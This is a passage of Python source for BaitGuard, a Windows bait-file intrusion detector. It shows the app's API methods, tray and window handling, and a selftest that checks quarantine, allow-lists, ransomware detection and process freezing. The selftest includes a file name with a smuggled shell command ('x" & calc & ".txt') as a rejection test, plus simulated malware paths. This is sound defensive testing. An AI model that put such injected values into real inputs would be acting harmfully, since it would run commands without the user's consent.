            close_alert(aid)

        # ---- Koeder verwalten. Ordner kommen aus dem Windows-Dialog, Pfade werden gegen baits.json geprueft.
        def bait_list(self):
            return {"kinds": {k: n for k, (n, _) in BAIT_KINDS.items()},
                    "baits": [{"path": x["path"], "movable": not x.get("root") and bool(bait_kind(x["path"]))}
                              for x in load_state()]}

        def create_bait(self, kind, name):
            if kind not in BAIT_KINDS or not isinstance(name, str):
                return "name"
            folder = pick_folder()
            return bait_change(lambda: add_custom_bait(folder, name.strip(), kind)) if folder else "cancel"

        def move_bait(self, path):
            if not isinstance(path, str) or path not in [x["path"] for x in load_state()]:
                return "gone"
            folder = pick_folder()
            return bait_change(lambda: move_bait(path, folder)) if folder else "cancel"

        def delete_bait(self, path):
            return bait_change(lambda: delete_bait(path)) if isinstance(path, str) else "gone"

        def restore_baits(self):
            return bait_change(lambda: save_json(RETIRED, []) or "")

        def resume(self, pid):
            # nur von uns eingefrorene Prozesse: andere PIDs koennten schon jemand anderem gehoeren
            if pid not in FROZEN:
                return ""
            try:
                if pid in FW_BLOCKED:
                    unblock_internet(FW_BLOCKED.pop(pid))
                resume_tree(pid)
                log(f"PID {pid} vom Benutzer fortgesetzt, Internet-Sperre aufgehoben")
            except psutil.Error as e:
                return str(e)
            return ""

        def kill(self, pid):
            if pid not in FROZEN:
                return ""
            try:
                exe = psutil.Process(pid).exe()
            except psutil.Error:
                exe = ""
            try:
                kill_tree(pid)
                log(f"PID {pid} vom Benutzer beendet")
            except psutil.Error as e:
                return str(e)
            if exe:
                threading.Thread(target=after_kill, args=(watcher, exe), daemon=True).start()
            return ""

        def quarantine(self):
            return [{"id": q["id"], "path": q.get("path", ""), "time": q.get("time", "")}
                    for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id")]

        def restore(self, qid):
            try:
                return tr(restore_file(qid))
            except OSError as e:
                return str(e)

        def delete_quarantined(self, qid):
            try:
                return tr(delete_quarantined(qid))
            except OSError as e:
                return str(e)

        def run_test(self):
            run_test()

        def scan_pc(self):
            scan_pc()

        def open_log(self):
            if os.path.exists(LOG):  # fester Editor: die .log-Verknuepfung steht in HKCU, jedes Programm koennte sie umbiegen
                subprocess.Popen([sysexe("notepad.exe"), LOG])

        def reset_alarm(self):
            set_alarm(False)

        def unblock_all(self):
            unblock_internet()
            FW_BLOCKED.clear()
            log("Alle Internet-Sperren aufgehoben")

        def remove_all(self):
            uninstall_baits()
            quit_app()

        def delete_all_baits(self):
            """Alle Koeder weg, BaitGuard laeuft weiter (andere Schutzfunktionen bleiben); zurueck ueber "Standard-Koeder zurueckholen"."""
            def change():
                errs = [delete_bait(x["path"]) for x in load_state()]
                return next((e for e in errs if e and e != "gone"), "")
            return bait_change(change)

        def add_allowed(self):
            """Programm selbst waehlen. Pfad aus dem Windows-Dialog, nie vom Fenster; nur signierte (wie "Immer erlauben")."""
            r = main.create_file_dialog(webview.FileDialog.OPEN, file_types=("EXE (*.exe)",))
            path = r[0] if r else ""
            if not path:
                return "cancel"
            if not path.lower().endswith(".exe") or not is_signed(path):
                return "unsigned"
            try:
                allow_program(path)
            except OSError as e:
                return str(e)
            log(f"Immer erlaubt (selbst hinzugefuegt): {path}")
            return ""

        def run_update(self):
            return tr(run_update())

        def allow(self, rid):
            with lock:
                row = next((r for r in rows if r["id"] == rid and r["allowable"]), None)
            if not row:
                return ""
            try:
                allow_program(row["process"])  # Pfad aus eigener Liste, nie vom Fenster
            except OSError as e:
                return str(e)
            log(f"Immer erlaubt: {row['process']}")
            return ""

        def allowed(self):
            return [a.get("path") for a in load_json(ALLOWED, []) if isinstance(a, dict)]

        def unallow(self, path):
            if isinstance(path, str):
                try:
                    unallow_program(path)
                except OSError as e:
                    return str(e)
                log(f"Erlaubnis entfernt: {path}")
            return ""

        def save_settings(self, data):
            old = dict(SETTINGS)
            load_settings({**SETTINGS, **data} if isinstance(data, dict) else SETTINGS)  # prueft Typen/Werte
            try:
                save_json(SETTINGS_FILE, SETTINGS)
            except OSError as e:
                SETTINGS.clear()
                SETTINGS.update(old)
                return tr(f"Einstellungen nicht gespeichert: {e}")
            changed = [k for k in SETTINGS if SETTINGS[k] != DEFAULT_SETTINGS[k]]
            log("Einstellungen gespeichert" + (f" (abweichend: {', '.join(changed)})" if changed else " (Standard)"))
            return ""

    api = Api()

    def _bridge():
        """Nur diese Methoden fuer JavaScript freigeben (Wrapper mit *args: kein Durchgriff auf Interna)."""
        out = []
        for _n in dir(api):
            if _n.startswith("_"):
                continue
            _fn = getattr(api, _n)
            if callable(_fn):
                _w = (lambda f: (lambda *a: f(*a)))(_fn)
                _w.__name__ = _n
                out.append(_w)
        return out

    bridge = _bridge()

    def expose_api(win):
        win.expose(*bridge)

    def pump():
        """Ereignisse -> Liste/Meldungs-Fenster; einmal pro Stunde: Wochenbericht faellig?"""
        checked = 0.0
        while not STOPPING.is_set():
            try:
                ev = events.get(timeout=0.5)
            except queue.Empty:
                ev = None
            if ev:
                is_alarm = ev.get("alarm", True)
                if is_alarm and not (not ev["frozen"] and ev["action"] in TOAST_ACTIONS):
                    set_alarm(True)
                with lock:
                    flags["seq"] += 1
                    row = {"id": flags["seq"], "time": datetime.datetime.now().strftime("%H:%M:%S"),
                           "prog": os.path.basename(ev["process"]) or "-", "process": ev["process"],
                           "pid": ev["pid"] or 0, "obj": os.path.basename(ev["object"]) or ev["object"],
                           "object": ev["object"], "what": ev["what"], "action": ev["action"],
                           "reaction": ev["reaction"], "frozen": ev["frozen"], "alarm": is_alarm,
                           "allowable": bool(ev.get("allowable"))}
                    rows.append(row)
                    del rows[:-500]  # nicht endlos wachsen
                quiet = ev.get("popup") or (is_alarm and not ev["frozen"] and row["action"] in TOAST_ACTIONS)
                if quiet:
                    notify(row)
                elif is_alarm:  # Infos nur in die Liste, kein Fenster
                    alert(row)
            if GITHUB_REPO and time.time() - flags.get("upd_checked", 0) >= 86400:
                flags["upd_checked"] = time.time()
                threading.Thread(target=check_update, daemon=True).start()
            if SETTINGS["weekly_report"] and time.time() - checked >= 3600:
                checked = time.time()
                try:
                    if weekly_due(datetime.datetime.now()):
                        with open(LOG, encoding="utf-8", errors="replace") as f:
                            infos, hits = weekly_summary(f, datetime.datetime.now())
                        events.put({"object": "Wochenbericht", "process": "", "pid": 0, "action": "Info",
                                    "what": f"{infos} harmlose Zugriffe geprueft, {hits} Treffer in 7 Tagen"
                                            + (" - Details im Protokoll" if hits else " - alles ruhig"),
                                    "reaction": None, "frozen": False, "alarm": False, "popup": True})
                except OSError as e:
                    log(f"Wochenbericht fehlgeschlagen: {e!r}")

    def is_zoomed():
        f = main.native
        return bool(f and ctypes.windll.user32.IsZoomed(ctypes.c_void_p(f.Handle.ToInt64())))

    def web_visible(on):
        """WebView2 selbst sichtbar/unsichtbar schalten. Ein verstecktes Fenster allein merkt die Seite nicht
        (document.hidden bleibt false) und zeichnet weiter mit voller Bildrate: gemessen ~1 CPU-Kern im Infobereich."""
        try:
            from System import Func, Type
            f = main.native
            if f is not None and f.webview.Visible != on:
                f.Invoke(Func[Type](lambda: setattr(f.webview, "Visible", on)))
        except Exception as e:
            log(f"WebView-Sichtbarkeit setzen fehlgeschlagen: {e!r}")

    parked = {"on": False}

    def hide_main():
        if main.native is None:
            return False
        park(main, True)
        parked["on"] = True

        def settle():  # nicht im Fenster-Thread: evaluate_js wartet auf ihn
            if str(main.native.WindowState) == "Minimized":
                main.restore()  # getarnt wieder gross malen lassen, sonst ist es beim Oeffnen schwarz
            pass_focus(main)
            main.run_js("window.__bgPause = true")
        threading.Thread(target=_safe_thread, args=(settle,), daemon=True).start()
        return False  # Schliessen = nur verstecken, Schutz laeuft weiter

    main = webview.create_window("BaitGuard", html=page, js_api=None, width=1080, height=700, min_size=(900, 560),
                                 hidden=True, frameless=True, easy_drag=False, background_color="#070910")
    expose_api(main)
    resizable_frameless(main)
    main.events.closing += hide_main
    main.events.minimized += lambda: web_visible(False)
    main.events.restored += lambda: web_visible(True)
    main.events.maximized += lambda: web_visible(True)

    def show_main():
        """Das getarnte Dashboard ist fertig gemalt: Seite weiterlaufen lassen und Tarnung weg - sofort da, ohne Schwarz."""
        warm_done.wait(8)  # Aufwaermen laeuft noch: nicht dazwischenfunken
        f = main.native
        if f is None:
            return
        web_visible(True)
        if not f.Visible:
            main.show()  # Notfall: Aufwaermen fehlgeschlagen
        if str(f.WindowState) == "Minimized":
            main.restore()
        if parked["on"]:
            try:
                main.run_js("window.__bgPause = false; if (!busy) refresh().catch(() => {})")
            except Exception:
                pass
            time.sleep(0.1)  # Hintergrund ein Bild weiterrechnen lassen, sonst springt er sichtbar
            park(main, False)
            parked["on"] = False
        ctypes.windll.user32.SetForegroundWindow(ctypes.c_void_p(f.Handle.ToInt64()))

    warm_done = threading.Event()

    def warm_up():
        """Beim Start einmal getarnt (unsichtbar, ohne Fokus, ohne Taskleisten-Knopf) an seinem Platz malen lassen:
        sonst laedt das Dashboard beim allerersten Oeffnen vor den Augen des Nutzers."""
        try:
            main.events.loaded.wait(30)
            f = main.native
            _cloak(main, True)
            u = ctypes.windll.user32
            main.move((u.GetSystemMetrics(0) - f.Width) // 2, (u.GetSystemMetrics(1) - f.Height) // 2)
            # WinForms-show() (rohes ShowWindow merkt WebView2 nicht: es bliebe leer), aber ohne dem laufenden
            # Spiel den Fokus zu nehmen: solange WS_EX_NOACTIVATE gesetzt ist, aktiviert Windows das Fenster nicht
            h = ctypes.c_void_p(f.Handle.ToInt64())
            gwl = ctypes.WinDLL("user32")
            gwl.GetWindowLongPtrW.restype = ctypes.c_ssize_t
            gwl.GetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int]
            gwl.SetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_ssize_t]
            ex = gwl.GetWindowLongPtrW(h, -20)  # GWL_EXSTYLE
            gwl.SetWindowLongPtrW(h, -20, ex | 0x08000000)  # WS_EX_NOACTIVATE
            try:
                main.show()
            finally:
                gwl.SetWindowLongPtrW(h, -20, ex)
            park(main, True)  # erst nach dem Anzeigen: Windows legt beim Anzeigen den Taskleisten-Knopf neu an
            parked["on"] = True
            main.evaluate_js("window.__painted = 0; requestAnimationFrame(() => requestAnimationFrame(() => { window.__painted = 1; }))")
            for _ in range(120):
                if main.evaluate_js("window.__painted") == 1:
                    break
                time.sleep(0.025)
            time.sleep(0.8)  # getarnt malt WebView2 langsamer: gemessen 0,7 s bis zum fertigen Bild
            main.run_js("window.__bgPause = true")
        except Exception as e:
            log(f"Aufwaermen des Fensters fehlgeschlagen: {e!r}")
        finally:
            warm_done.set()
            t0 = psutil.Process().create_time()
            log(f"Startzeit: Schutz aktiv nach {t_guard - t0:.1f} s, Dashboard bereit nach {time.time() - t0:.1f} s")

    # Fenster lebt versteckt im Infobereich (Pfeil ^ unten rechts)
    tray = make_tray(show_main, lambda: set_alarm(False), quit_app)
    tray.run_detached()
    log(f"Gestartet, {len(state)} Koeder")
    threading.Thread(target=pump, daemon=True).start()
    threading.Thread(target=warm_up, daemon=True).start()

    def show_requests():
        """--show: beim Start (Setup, Startmenue) und spaeter auf Zuruf einer zweiten Instanz das Fenster zeigen.
        Ohne --show (Autostart, Minuten-Aufgabe) bleibt BaitGuard still im Infobereich."""
        if "--show" in sys.argv:
            k32.SetEvent(show_ev)
        while show_ev and not STOPPING.is_set():
            if k32.WaitForSingleObject(show_ev, 1000) == 0:
                warm_done.wait(60)  # erster Start: das Aufwaermen schiebt das Fenster sonst danach wieder weg
                show_main()
    threading.Thread(target=_safe_thread, args=(show_requests,), daemon=True).start()
    webview.start(private_mode=True)  # kein eigener Profilordner: Edge-Unterprozesse duerfen nicht in APP_DIR schreiben


def shield_icon(alarm):
    """Gruenes Schild mit Haken = alles ruhig, rotes Schild mit X = Koeder wurde angefasst."""
    from PIL import Image, ImageDraw
    img = Image.new("RGBA", (64, 64), (0, 0, 0, 0))
    d = ImageDraw.Draw(img)
    d.polygon([(32, 4), (58, 14), (54, 40), (32, 60), (10, 40), (6, 14)], fill=RED if alarm else GREEN)
    if alarm:
        d.line([(21, 19), (43, 41)], fill="white", width=7)
        d.line([(43, 19), (21, 41)], fill="white", width=7)
    else:
        d.line([(20, 32), (29, 41), (45, 23)], fill=BG, width=6)
    return img


# Tray-Menue (0-2), Tooltip (3-4), Meldungsfenster-Titel, Hinweis in der Benachrichtigung, Update-Antwort
TRAY_TEXT = {"de": ("BaitGuard oeffnen", "Alarm zuruecksetzen", "Schutz beenden", "BaitGuard - Schutz aktiv",
                    "BaitGuard - ZUGRIFF AUF KOEDER ERKANNT!", "Verdaechtiger Zugriff", "im Dashboard: Immer erlauben",
                    "Keine neuere Version gefunden"),
             "en": ("Open BaitGuard", "Reset alarm", "Stop protection", "BaitGuard - protection active",
                    "BaitGuard - BAIT ACCESS DETECTED!", "Suspicious access", "dashboard: Always allow", "No newer version found"),
             "es": ("Abrir BaitGuard", "Restablecer alarma", "Detener protección", "BaitGuard - protección activa",
                    "BaitGuard - ¡ACCESO A CEBO DETECTADO!", "Acceso sospechoso", "panel: Permitir siempre",
                    "No hay una versión más nueva"),
             "fr": ("Ouvrir BaitGuard", "Réinitialiser l'alarme", "Arrêter la protection", "BaitGuard - protection active",
                    "BaitGuard - ACCÈS À UN APPÂT DÉTECTÉ !", "Accès suspect", "tableau de bord : Toujours autoriser",
                    "Aucune version plus récente"),
             "it": ("Apri BaitGuard", "Azzera allarme", "Interrompi protezione", "BaitGuard - protezione attiva",
                    "BaitGuard - ACCESSO A UN'ESCA RILEVATO!", "Accesso sospetto", "dashboard: Consenti sempre",
                    "Nessuna versione più recente"),
             "nl": ("BaitGuard openen", "Alarm resetten", "Bescherming stoppen", "BaitGuard - bescherming actief",
                    "BaitGuard - TOEGANG TOT LOKAAS GEDETECTEERD!", "Verdachte toegang", "dashboard: Altijd toestaan",
                    "Geen nieuwere versie gevonden"),
             "pt": ("Abrir BaitGuard", "Redefinir alarme", "Parar proteção", "BaitGuard - proteção ativa",
                    "BaitGuard - ACESSO A ISCA DETECTADO!", "Acesso suspeito", "painel: Permitir sempre",
                    "Nenhuma versão mais recente"),
             "pl": ("Otwórz BaitGuard", "Resetuj alarm", "Zatrzymaj ochronę", "BaitGuard - ochrona aktywna",
                    "BaitGuard - WYKRYTO DOSTĘP DO PRZYNĘTY!", "Podejrzany dostęp", "panel: Zawsze zezwalaj",
                    "Brak nowszej wersji"),
             "tr": ("BaitGuard'ı aç", "Alarmı sıfırla", "Korumayı durdur", "BaitGuard - koruma etkin",
                    "BaitGuard - YEM DOSYASINA ERİŞİM ALGILANDI!", "Şüpheli erişim", "panel: Her zaman izin ver",
                    "Daha yeni sürüm yok"),
             "ru": ("Открыть BaitGuard", "Сбросить тревогу", "Остановить защиту", "BaitGuard - защита активна",
                    "BaitGuard - ОБНАРУЖЕН ДОСТУП К ПРИМАНКЕ!", "Подозрительный доступ", "панель: Всегда разрешать",
                    "Новой версии нет")}


def make_tray(on_open, on_reset, on_quit):
    import pystray
    t = lambda i: lambda item: TRAY_TEXT[cur_lang()][i]  # Text bei jedem Oeffnen neu: folgt dem Sprachwechsel
    menu = pystray.Menu(pystray.MenuItem(t(0), lambda: on_open(), default=True),
                        pystray.MenuItem(t(1), lambda: on_reset()),
                        pystray.MenuItem(t(2), lambda: on_quit()))
    return pystray.Icon("BaitGuard", shield_icon(False), TRAY_TEXT[cur_lang()][3], menu)


# ---------------------------------------------------------------- Selbsttest

def selftest():
    globals()["LOG"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest.log")  # Testeintraege nie ins echte Protokoll
    load_settings({"reaction": "boom", "full_scan_days": 99, "block_internet": "ja", "guard_dns": False, "x": 1})
    assert SETTINGS["reaction"] == "freeze" and SETTINGS["full_scan_days"] == 30  # kaputte Werte -> Standard
    assert SETTINGS["block_internet"] is True and SETTINGS["guard_dns"] is False and "x" not in SETTINGS
    load_settings({"reaction": "warn"})
    _w = Watcher(queue.Queue())
    _w._act({"process": "C:\\Temp\\evil.exe", "pid": 0x7777, "object": "x", "mask": 1, "time": None}, "gelesen", True)
    assert _w.q.get()["action"] == "nur gewarnt (Einstellung)"  # warnen = nichts einfrieren
    assert full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9), 7)
    assert not full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9))
    load_settings({})
    assert SETTINGS["weekly_report"] is False  # Wochenbericht nur auf Wunsch
    assert SETTINGS["language"] == "auto" and cur_lang() == ui_lang()
    load_settings({"language": "en"})
    assert cur_lang() == "en"
    load_settings({"language": "fr"})
    assert cur_lang() == "fr"
    load_settings({"language": "xx"})
    assert SETTINGS["language"] == "auto"  # unbekannt -> automatisch
    assert set(TRAY_TEXT) == set(LANGS[1:]) == set(EVENT_TEXT) | {"de", "en"} == set(WIN_LANG.values())
    assert all(len(t) == 8 for t in TRAY_TEXT.values())
    _en_keys = [d for d, _ in EN]
    for _lang, _tab in EVENT_TEXT.items():
        assert len(_tab) == len(EVENT_KEYS) and set(_tab) <= set(_en_keys), _lang
        for _de, _txt in _tab.items():  # jeder Text kommt genau so heraus (keine Ueberschneidung mit anderen Eintraegen)
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate("EINGEFROREN + Internet gesperrt", "es") == "CONGELADO + Internet bloqueado"
    assert translate("Virensuche wurde ausgeschaltet", "pl") == "Virus scanning was turned off"  # fehlt -> englisch
    load_settings({})
    # eigene Koeder
    import tempfile
    _prof = tempfile.mkdtemp()
    _sub = os.path.join(_prof, "Desktop")
    os.makedirs(_sub)
    assert custom_bait_problem(_sub, "Bank.csv", "bank", 0, _prof) == ""
    assert custom_bait_problem(_sub, "Bank.csv", "bank", MAX_CUSTOM, _prof) == "limit"
    assert custom_bait_problem(_sub, "Bank.csv", "boom", 0, _prof) == "name"
    for _bad in ("..\\x.txt", "a/b.txt", "x.txt:ads", "bild.jpg", "CON.txt", "x.txt.", "", "x" * 81 + ".txt"):
        assert custom_bait_problem(_sub, _bad, "bank", 0, _prof) == "name", _bad
    assert custom_bait_problem(tempfile.gettempdir(), "x.txt", "bank", 0, _prof) == "folder"  # ausserhalb
    assert custom_bait_problem(_prof + "\\OneDrive", "x.txt", "bank", 0, _prof) == "folder"
    open(os.path.join(_sub, "echt.txt"), "w").close()
    assert custom_bait_problem(_sub, "echt.txt", "bank", 0, _prof) == "exists"  # echte Datei nie ueberschreiben
    shutil.rmtree(_prof)
    assert custom_bait_problem(os.path.join(_sub, *["y" * 40] * 5), "a.txt", "bank", 0, _prof) == "folder"  # zu lang/fehlt
    _j = os.path.join(_prof, "j.json")
    save_json(_j, [1])
    save_json(_j, [2])
    assert load_json(_j, None) == [2] and not os.path.exists(_j + ".tmp")
    _c = bait_chain(os.path.join(_sub, "a", "b.txt"), None)
    assert bait_chain("C:\\p\\Electrum\\w\\f", "C:\\p\\Electrum")[-1] == "C:\\p\\Electrum"
    assert _c[:2] == [os.path.join(_sub, "a", "b.txt"), os.path.join(_sub, "a")]
    assert bait_kind("C:\\x\\Desktop\\wallet-seed.txt") == "seed" and bait_kind("C:\\x\\Login Data") is None
    globals()["CUSTOM"] = os.path.join(os.environ.get("TEMP", "."), "bg_custom_test.json")
    _home = os.environ["USERPROFILE"]
    save_json(CUSTOM, [{"path": os.path.join(_home, 'a.txt'), "kind": "seed"},
                       {"path": os.path.join(_home, 'x" & calc & ".txt'), "kind": "seed"},  # Injektion
                       {"path": os.path.join(_home, 'b.exe'), "kind": "seed"},               # falsche Endung
                       {"path": "C:\\Windows\\evil.txt", "kind": "seed"}])                # ausserhalb Profil
    assert [os.path.basename(c["path"]) for c in custom_baits()] == ["a.txt"], custom_baits()
    os.remove(CUSTOM)
    globals()["CUSTOM"] = os.path.join(globals()["APP_DIR"], "custom_baits.json")
    assert all(isinstance(f(), bytes) and len(f()) > 20 for _, f in BAIT_KINDS.values())
    # Ransomware-Verhalten
    assert ransom_hit("C:\\Users\\x\\Documents\\Steuer.docx.locked", 11)
    assert ransom_hit("C:\\Users\\x\\OneDrive\\Bilder\\Urlaub.jpg", 26)
    assert not ransom_hit("C:\\Users\\x\\Documents\\neu.docx", 11)  # normales Speichern
    assert not ransom_hit("C:\\Users\\x\\Desktop\\film.mp4.crdownload", 11)  # Browser-Download
    assert not ransom_hit("C:\\Users\\x\\AppData\\Local\\Temp\\a.docx.x", 11)  # kein Benutzerordner
    assert not ransom_hit("C:\\Users\\x\\Documents\\a.zip.7z", 11)  # Archiv in Archiv
    _rw = Watcher(queue.Queue())
    _rev = {"process": "C:\\Temp\\crypt.exe", "pid": 0x7778, "object": "", "mask": 0, "time": None,
            "id": 26, "data": {}}
    load_settings({"reaction": "warn"})
    for _i in range(RANSOM_LIMIT - 1):
        _rw._ransom(dict(_rev, data={"TargetFilename": f"C:\\Users\\x\\Documents\\f{_i}.docx"}), True)
    assert _rw.q.empty()
    _rw._ransom(dict(_rev, data={"TargetFilename": "C:\\Users\\x\\Documents\\last.docx"}), True)
    assert "Ransomware" in _rw.q.get()["what"]
    load_settings({})
    assert version_tuple("v1.2.10") > version_tuple("1.2.9") and version_tuple("") == ()
    assert to_en("EINGEFROREN + Internet gesperrt") == "FROZEN + internet blocked" and to_en("xyz") == "xyz"
    for _de, _en in EN:
        assert to_en(_de) == _en, (_de, to_en(_de))
    assert to_en("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)").startswith("Real-time")
    assert "Manipulation" not in to_en("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten")
    # Quarantaene: nie Windows/Program Files/Skript-Programme
    assert not quarantine_ok("C:\\Windows\\System32\\cmd.exe") and not quarantine_ok("")
    assert not quarantine_ok(os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "x.exe"))
    globals()["QUARANTINE_DIR"] = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_quarantine")
    globals()["QUARANTINE"] = QUARANTINE_DIR + ".json"
    _bad = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_evil.exe")
    with open(_bad, "wb") as f:
        f.write(b"MZ boese " + os.urandom(8))
    assert quarantine_ok(_bad)
    _dest = quarantine_file(_bad)
    assert _dest and not os.path.exists(_bad) and os.path.isfile(_dest)
    _qid = os.path.basename(_dest).split(".")[0]
    assert restore_file("../../x") == "nicht gefunden" and restore_file(_qid) == "" and os.path.isfile(_bad)
    _dest = quarantine_file(_bad)
    assert delete_quarantined(_qid) == "" and not os.path.exists(_dest) and load_json(QUARANTINE, None) == []
    shutil.rmtree(QUARANTINE_DIR, ignore_errors=True)
    os.remove(QUARANTINE)
    globals()["ALLOWED"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_allowed.json")
    _app = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_app.exe")
    with open(_app, "wb") as f:
        f.write(b"MZ echt")
    save_json(ALLOWED, [])
    assert not is_allowed(_app)
    allow_program(_app)
    allow_program(_app)  # doppelt erlauben = ein Eintrag
    assert is_allowed(_app) and is_allowed(_app.upper()) and len(load_json(ALLOWED, [])) == 1
    time.sleep(0.05)
    with open(_app, "wb") as f:
        f.write(b"MZ boese")  # ausgetauscht -> Erlaubnis gilt nicht mehr
    assert not is_allowed(_app) and not is_allowed("") and not is_allowed(_app, {"kaputt": 1})
    unallow_program(_app)
    assert load_json(ALLOWED, None) == []
    os.remove(_app)
    os.remove(ALLOWED)
    # Fremde Aenderung an Einstellungen wird zurueckgeschrieben; eigene (save_json) nicht
    _sf = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_settings.json")
    save_json(_sf, {"reaction": "freeze"})
    assert check_foreign_edits([_sf]) == []
    with open(_sf, "w", encoding="utf-8") as f:
        f.write('{"reaction": "warn"}')
    assert check_foreign_edits([_sf]) == [os.path.basename(_sf)] and load_json(_sf, {}) == {"reaction": "freeze"}
    os.remove(_sf)
    # Systempfade kommen nicht aus (vom Benutzer setzbaren) Umgebungsvariablen
    _old = os.environ["ProgramData"]
    os.environ["ProgramData"] = os.path.join(os.environ["TEMP"], "evil")
    _harden_environment()
    assert os.environ["ProgramData"] == _old and os.path.basename(SYSTEM32).lower() == "system32"
    _now = datetime.datetime(2026, 3, 10, 12, 0, 0)
    assert weekly_summary(["2026-03-09 10:00:00  Info: chrome liest Chrome (erlaubt)",
                           "2026-03-09 11:00:00  EINGEFROREN: C:\\evil.exe (PID 5) hat x gelesen",
                           "2026-03-01 11:00:00  EINGEFROREN: alt, zaehlt nicht", "kaputt"], _now) == (1, 1)
    globals()["WEEKLY"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_weekly.txt")
    if os.path.exists(WEEKLY):
        os.remove(WEEKLY)
    assert not weekly_due(_now) and not weekly_due(_now + datetime.timedelta(days=6))
    assert weekly_due(_now + datetime.timedelta(days=7)) and not weekly_due(_now + datetime.timedelta(days=8))
    os.remove(WEEKLY)
    _html = open(UI_FILE, encoding="utf-8").read()
    assert _html.count("innerHTML") == 1, "Ereignistexte nur per textContent (Malware-Namen nie als HTML)"
    assert ui_lang() in ("de", "en")
    globals()["LAST_SEEN"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_last_seen.txt")
    import psutil as _ps
    _c = subprocess.Popen('cmd /c ping -n 30 127.0.0.1 >nul', creationflags=subprocess.CREATE_NO_WINDOW)
    time.sleep(0.5)
    _p = _ps.Process(_c.pid)
    _p.suspend()
    _orig = {t.id for t in _p.threads()}
    assert not thawed(_p, _orig) and _p.status() == _ps.STATUS_STOPPED  # angehalten bleibt angehalten
    _p.resume()
    assert thawed(_p, _orig)  # von aussen fortgesetzt = erkannt
    _p.kill()
    import win32security
    acl = win32security.ACL()  # SACL-Suche ohne Admin-Rechte pruefen (nur im Speicher)
    acl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, 0, READ_DATA, _sids()[0], True, False)
    assert _store_ace(acl) == 0 and _store_ace(None) is None
    assert defender_scan("gibt-es-nicht-4711.dll") is None  # Fehlercode 2 darf nie "Schadsoftware" heissen
    if os.path.isfile(MPCMDRUN):
        assert defender_scan("msv1_0.dll") is False  # relativer Name -> System32, sauber
    import tempfile
    import psutil
    global APP_DIR, LOG
    APP_DIR = tempfile.mkdtemp()  # Test-Protokoll nicht in den echten Datenordner schreiben
    LOG = os.path.join(APP_DIR, "events.log")
    assert describe_mask(0x2) == "veraendert/ueberschrieben" and describe_mask(0x3) == "gelesen"
    # Starter (Dropper) wird gefunden, mit eingefroren und mit fortgesetzt; die Kette endet beim eigenen Prozess
    drop = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                             "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);time.sleep(30)"])
    time.sleep(1.5)
    dk = psutil.Process(drop.pid).children(recursive=True)[-1]
    chain = [d for d, _ in droppers(dk.pid, os.getpid())]
    assert drop.pid in chain and os.getpid() not in chain, chain
    assert freeze(dk.pid) == "EINGEFROREN" and all(freeze(d) == "EINGEFROREN" for d in chain)
    DROPPERS[dk.pid] = chain
    resume_tree(dk.pid)
    assert psutil.Process(drop.pid).status() != psutil.STATUS_STOPPED and not DROPPERS and drop.pid not in FROZEN
    kill_tree(drop.pid)
    # Einfrieren erfasst Kindprozesse; von aussen auftauen -> Waechter beendet den ganzen Baum
    parent = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                               "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);"
                               "time.sleep(30)"])
    time.sleep(1.5)
    pp = psutil.Process(parent.pid)
    kid = pp.children()[0]
    assert freeze(parent.pid) == "EINGEFROREN"
    assert pp.status() == psutil.STATUS_STOPPED and kid.status() == psutil.STATUS_STOPPED
    w = Watcher(queue.Queue())
    threading.Thread(target=frozen_watch, args=(w,), daemon=True).start()
    pp.resume()  # "Malware-Helfer" taut auf
    time.sleep(2.5)
    assert not pp.is_running() and not kid.is_running(), "aufgetauter Prozess nicht beendet"
    assert "aufgetaut" in w.q.get_nowait()["what"]
    head = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4663</EventID>'
            '<TimeCreated SystemTime="2026-12-01T21:58:16.1234567Z"/></System><EventData>')
    xml = (head + '<Data Name="ObjectName">C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet</Data>'
           '<Data Name="AccessMask">0x10000</Data><Data Name="ProcessId">0x1a2c</Data>'
           '<Data Name="ProcessName">C:\\Temp\\evil.exe</Data></EventData></Event>')
    ev = parse_event(xml)
    assert ev["id"] == 4663 and ev["pid"] == 0x1a2c and ev["process"] == "C:\\Temp\\evil.exe", ev
    assert ev["object"].endswith("default_wallet") and ev["time"].microsecond == 123456, ev
    assert describe_mask(ev["mask"]) == "verschoben/umbenannt/geloescht"
    assert describe_mask(0x1) == "gelesen" and describe_mask(0x40000) == "Rechte/Besitzer geaendert"
    empty = parse_event('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"/>')
    assert empty["id"] == 0 and empty["pid"] == 0 and empty["object"] == ""
    assert classify("C:\\Temp\\evil.exe", 6700, 1) == "freeze"
    assert classify("C:\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"  # falscher Ort = nicht vertraut
    assert classify("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", 6700, 1) == "ignore"
    assert classify("C:\\Windows\\explorer.exe", 6700, 1) == "alert"
    assert classify("C:\\Users\\x\\explorer.exe", 6700, 1) == "freeze"
    assert classify("", 4, 1) == "alert" and classify("", 0, 1) == "ignore"
    assert classify("C:\\a.exe", 77, 77) == "ignore"
    specs = bait_specs("A", "L", "C:\\Users\\x\\OneDrive\\Desktop")
